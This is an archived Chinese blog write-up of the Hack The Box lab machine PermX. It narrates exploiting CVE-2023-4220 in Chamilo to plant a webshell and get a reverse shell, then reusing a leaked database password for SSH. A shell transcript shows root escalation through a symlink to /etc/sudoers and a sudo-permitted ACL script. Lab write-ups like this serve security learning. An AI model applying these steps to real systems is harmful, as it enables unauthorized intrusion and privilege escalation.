---
title: HTB PERMX
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2024/07/10/HTB%20season
published_at: '2024-07-09'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB PERMX 逛htb的时候发现有个seasonal挑战 看看又是简单题 我就玩玩 这次我选择使用window 的openvpn链接上那边环境 方便我使用本地的工具啥的 扫到了奇奇怪怪的服务 先访问80端口 域名为http://permx.htb/
  写入hosts文件之后成功访问 没什么东西 好像是静态网页爆破一...
license: 版权归原作者所有
content_hash: sha256:3f567493ff583113604e06f7586d17d73886f7b074f447bc0d1a00ecb0a83db2
---

> **原文标题**：HTB PERMX
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2024/07/10/HTB%20season>
> **发布日期**：2024-07-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 逛htb的时候发现有个seasonal挑战 看看又是简单题 我就玩玩

![image-20240711095003354](./images/01.webp)

这次我选择使用window 的openvpn链接上那边环境 方便我使用本地的工具啥的

![image-20240711100041758](./images/02.webp)

扫到了奇奇怪怪的服务 先访问80端口

![image-20240711100148995](./images/03.webp)

 域名为<http://permx.htb/> 写入hosts文件之后成功访问

![image-20240711110150245](./images/04.webp)

没什么东西 好像是静态网页
爆破一下子域名

![image-20240711110335882](./images/05.webp)

爆破出来一个lms域名

![image-20240711110428601](./images/06.webp)

一个cms 上网查到一个cve CVE-2023-4220-Chamilo

直接存在工具 拿来打

![image-20240711110655845](./images/07.webp)

成功写入webshell

![image-20240711110720657](./images/08.webp)

使用工具反弹shell出来

查看本地ip

![image-20240711110828594](./images/09.webp)

![image-20240711110922433](./images/10.webp)

当前是wwwdata权限 无权进入mtz 的home

注意到存在/var/www/chamilo/app/config目录

读取到数据库

![image-20240711111433681](./images/11.webp)

chamilo 03F6lY3uXAP2bkW8

数据库翻了翻 没找到什么关键信息 猜测数据库和ssh同密码

![image-20240711111859218](./images/12.webp)

尝试直接ssh登录 成功登录

![image-20240711112002916](./images/13.webp)

尝试提权

![image-20240711112023669](./images/14.webp)

注意到存在 /opt/acl.sh 可以给任意用户 任意文件的任意权限

我们可以给与/etc/sudoers rwx权限 给与sudo su 权限 使得可以无密码su

```shell
mtz@permx:~$ bash  /opt/acl.sh
Usage: /opt/acl.sh user perm file
mtz@permx:~$
mtz@permx:~$ sudo /opt/acl.sh mtz rwx /home/mtz/sudoers
Target must be a file.
mtz@permx:~$ nano /etc/sudoers
mtz@permx:~$ nano /etc/sudoers
mtz@permx:~$ ln -s /etc/sudoers /home/mtz/sudoerse/mtz/sudoers
mtz@permx:~$ sudo /opt/acl.sh mtz rwx /home/mtz/sudoers
mtz@permx:~$ nano /etc/sudoers
mtz@permx:~$ mtz@permx:~$ sudo su
root@permx:/home/mtz# cd
root@permx:~# ls
backup  reset.sh  root.txt
root@permx:~# cat root.txt
41c0e26321b302f3140a5063676d9393
root@permx:~#
```

写入

```
mtz   ALL(ALL:ALL)   ALL
```

即可获得root
